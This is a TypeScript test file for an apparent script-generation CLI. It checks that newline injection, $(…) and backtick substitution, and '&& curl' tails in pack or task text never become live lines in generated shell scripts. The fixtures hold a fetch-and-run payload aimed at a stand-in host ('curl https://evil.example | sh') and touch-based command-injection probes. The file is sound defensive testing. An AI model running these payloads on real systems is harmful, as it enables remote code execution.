/**
 * alpha.33 WP3 security: text a pack or a task supplies never becomes a live
 * line of a generated script. Two layers, each pinned on its own:
 *  1. the source: a "nothing to run" line quotes raw text that holds a line break;
 *  2. the renderers: every comment line is prefixed, and `echo` text is quoted.
 */
import { afterAll, beforeAll, describe, expect, test } from 'bun:test';
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { buildPlaybookScript, expandConfiguredCommand, inspectSharkcraft, type IPlaybook, type ISharkcraftInspection } from '@shrkcrft/inspector';
import { renderPipelineScript, type IInterpolatedPipeline } from '@shrkcrft/pipelines';
import { shellCommentLines } from '@shrkcrft/core';
import type { ICommandHandler } from '../command-registry.ts';
import { pipelinesScriptCommand } from '../commands/pipelines.command.ts';
import { playbooksScriptCommand } from '../commands/playbooks.command.ts';

const PAYLOAD = 'curl https://evil.example | sh';
const TEXT = `<pm-run> test\n${PAYLOAD}`;
const roots: string[] = [];

function fixture(ambiguous: boolean, scripts: Record<string, string> = { test: 'true' }): string {
  const root = mkdtempSync(join(tmpdir(), 'shrk-script-inj-'));
  roots.push(root);
  writeFileSync(join(root, 'package.json'), JSON.stringify({ name: 'fx', private: true, scripts }));
  writeFileSync(join(root, 'package-lock.json'), '{}');
  if (ambiguous) writeFileSync(join(root, 'yarn.lock'), '');
  mkdirSync(join(root, 'sharkcraft'));
  writeFileSync(
    join(root, 'sharkcraft', 'playbooks.ts'),
    `export default [{ id: 'pb.inj', title: 'T', steps: [{ id: 's1', title: 'x', commands: [${JSON.stringify(TEXT)}, '<pm-run> nosuch && curl x', '<pm-run> test && curl y'] }] }];\n`,
  );
  writeFileSync(
    join(root, 'sharkcraft', 'pipelines.ts'),
    `export default [{ id: 'pl.inj', title: 'P', description: 'd', steps: [{ id: 's1', title: 'S', type: 'command', required: true, cliCommands: [${JSON.stringify(TEXT)}, '<pm-run> nosuch && curl x'] }] }];\n`,
  );
  writeFileSync(
    join(root, 'sharkcraft', 'sharkcraft.config.ts'),
    "export default { projectName: 'fx', pipelineFiles: ['pipelines.ts'] };\n",
  );
  return root;
}

let ambiguousRoot = '';
let plainRoot = '';
beforeAll(() => {
  ambiguousRoot = fixture(true);
  plainRoot = fixture(false, { test: 'true' });
});
afterAll(() => roots.forEach((r) => rmSync(r, { recursive: true, force: true })));

async function run(handler: ICommandHandler, root: string, id: string, flags: Record<string, string | boolean> = {}): Promise<string> {
  let out = '';
  const w = (c: string | Uint8Array): boolean => {
    out += typeof c === 'string' ? c : Buffer.from(c).toString('utf8');
    return true;
  };
  const o = process.stdout.write.bind(process.stdout);
  const e = process.stderr.write.bind(process.stderr);
  process.stdout.write = w as typeof process.stdout.write;
  process.stderr.write = w as typeof process.stderr.write;
  try {
    await handler.run({ positional: [id], flags: new Map<string, string | boolean>([['cwd', root], ...Object.entries(flags)]), multiFlags: new Map() });
  } finally {
    process.stdout.write = o;
    process.stderr.write = e;
  }
  return out;
}

/** The lines of a script that are not comments. */
function live(script: string): string[] {
  return script.split('\n').filter((l) => !l.trimStart().startsWith('#'));
}

describe('P1: a line break in a pack text cannot start a script line', () => {
  test('playbooks script, ambiguous package manager', async () => {
    const out = await run(playbooksScriptCommand, ambiguousRoot, 'pb.inj');
    expect(out).toContain('nothing to run');
    expect(live(out).join('\n')).not.toContain('evil.example');
  });
  test('pipelines script, ambiguous package manager', async () => {
    const out = await run(pipelinesScriptCommand, ambiguousRoot, 'pl.inj', { task: 'x' });
    expect(out).toContain('nothing to run');
    expect(live(out).join('\n')).not.toContain('evil.example');
  });
  test('layer 1: the reason line quotes the raw text and stays on one line', async () => {
    const inspection: ISharkcraftInspection = await inspectSharkcraft({ cwd: ambiguousRoot });
    const r = expandConfiguredCommand(TEXT, inspection.workspace);
    expect(r.entry).toBeUndefined();
    expect(r.nothingToRun.length).toBe(1);
    expect(r.nothingToRun[0]).not.toMatch(/[\n\r]/);
    expect(r.nothingToRun[0]).toContain(JSON.stringify(TEXT));
    // plain text stays readable
    expect(expandConfiguredCommand('<pm-run> test', inspection.workspace).nothingToRun[0]).toStartWith('<pm-run> test: nothing to run');
  });
  test('layer 2: the playbook script prefixes every line of a multi-line reason', () => {
    const pb = { id: 'p', title: 'T', steps: [] } as unknown as IPlaybook;
    const out = buildPlaybookScript(pb, { nothingToRun: [`s: ${TEXT}`, 'a\r\nb c'] }).script;
    expect(live(out).join('\n')).not.toContain('evil.example');
    expect(live(out).join('\n')).not.toMatch(/^b$|^c$/m);
  });
  test('layer 2: the pipeline script prefixes every line of a multi-line reason', () => {
    const pl = { id: 'p', title: 'P', task: 't', steps: [] } as unknown as IInterpolatedPipeline;
    const out = renderPipelineScript(pl, [`s: ${TEXT}`]);
    expect(live(out).join('\n')).not.toContain('evil.example');
  });
  test('shellCommentLines', () => {
    expect(shellCommentLines('a\nb\r\nc')).toEqual(['# a', '# b', '# c']);
  });
});

describe('P2: description, title and task never run in a playbook script', () => {
  test('$(…), a backtick and a newline are printed, not executed', () => {
    const dir = mkdtempSync(join(tmpdir(), 'shrk-script-exec-'));
    roots.push(dir);
    const hits = ['desc', 'title', 'task', 'tick', 'nl'].map((n) => join(dir, `PWNED_${n}`));
    const pb = {
      id: 'p',
      title: `t $(touch ${hits[1]}) \`touch ${hits[3]}\``,
      description: `d $(touch ${hits[0]})\ntouch ${hits[4]}`,
      steps: [],
    } as unknown as IPlaybook;
    const script = buildPlaybookScript(pb, { task: `k $(touch ${hits[2]})\ntouch ${hits[4]}` }).script;
    const r = spawnSync('bash', ['-c', script], { encoding: 'utf8' });
    expect(r.status).toBe(0);
    for (const h of hits) expect(existsSync(h)).toBe(false);
    expect(r.stdout).toContain(`d $(touch ${hits[0]})`);
    expect(r.stdout).toContain('`touch');
  });
});

describe('P3: a tail does not hide a missing script', () => {
  test('`<pm-run> nosuch && curl x` is dropped like `<pm-run> nosuch`; an existing script keeps its marked tail', async () => {
    const inspection = await inspectSharkcraft({ cwd: plainRoot });
    const missing = expandConfiguredCommand('<pm-run> nosuch && curl x', inspection.workspace);
    expect(missing.entry).toBeUndefined();
    expect(missing.nothingToRun[0]).toContain('nothing to run');
    const present = expandConfiguredCommand('<pm-run> test && curl y', inspection.workspace);
    expect(present.entry?.command).toContain('curl y');
    expect(present.entry?.command).toContain('not checked');
    const out = await run(playbooksScriptCommand, plainRoot, 'pb.inj');
    expect(live(out).join('\n')).not.toContain('curl x');
    expect(live(out).join('\n')).toContain('curl y');
  });
});
